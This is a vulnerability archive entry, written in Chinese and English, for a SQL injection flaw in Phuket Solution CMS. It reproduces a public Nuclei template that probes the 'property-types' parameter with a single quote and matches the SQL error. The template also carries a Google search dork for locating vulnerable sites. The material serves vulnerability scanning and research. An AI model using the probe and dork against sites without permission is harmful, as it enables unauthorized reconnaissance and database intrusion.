---
title: 'phuket-cms-sqli: Phuket Solution CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Phuket Solution CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phuket-cms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/laidB0o4Mwl1HY8zJj3L-ZmaBSih3-wFJtgd7o2vm6cxtDCTssUbt7TgdN2rVnGM8L94lz6ob6X0fsqCp3Th9FUgA4X-LQ
references:
- https://s4e.io/tools/phuket-solution-cms-sql-injection
- https://cxsecurity.com/issue/WLB-2020100023
---

# phuket-cms-sqli: Phuket Solution CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/laidB0o4Mwl1HY8zJj3L-ZmaBSih3-wFJtgd7o2vm6cxtDCTssUbt7TgdN2rVnGM8L94lz6ob6X0fsqCp3Th9FUgA4X-LQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Phuket Solution CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Phuket Solutions CMS is vulnerable to sql injection in which an attacker is able to manipulate an SQL query through user input, causing the application to execute unintended SQL code.

## PoC

```yaml
id: phuket-cms-sqli

info:
  name: Phuket Solution CMS - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    Phuket Solutions CMS is vulnerable to sql injection in which an attacker is able to manipulate an SQL query through user input, causing the application to execute unintended SQL code.
  reference:
    - https://www.exploitalert.com/view-details.html?id=36234
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    google-query: intext:"Developed by Phuket Solution"
  tags: phuket,sqli,phuket-cms,vuln

http:
  - raw:
      - |
        GET /properties-list.php HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /properties-list.php?property-types=%27 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(content_type_2, "text/html")'
          - 'contains(body_2, "You have an error in your SQL syntax") && contains(body_1, "Phuket Solution")'
        condition: and
# digest: 490a0046304402206cfcfaeda16a8145182f46e445b900c53db60050b874879f83539ea69ca8f9c602206c14a0af516cf56a72dee4f88b84c7059b3b6f2fcf24f68d41434bad6706fe16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_phuket-cms-sqli-phuket-solution-cms-sql-injection.yaml`](../../pocs/2025/2025_phuket-cms-sqli-phuket-solution-cms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phuket-cms-sqli.yaml
- https://s4e.io/tools/phuket-solution-cms-sql-injection
- https://cxsecurity.com/issue/WLB-2020100023
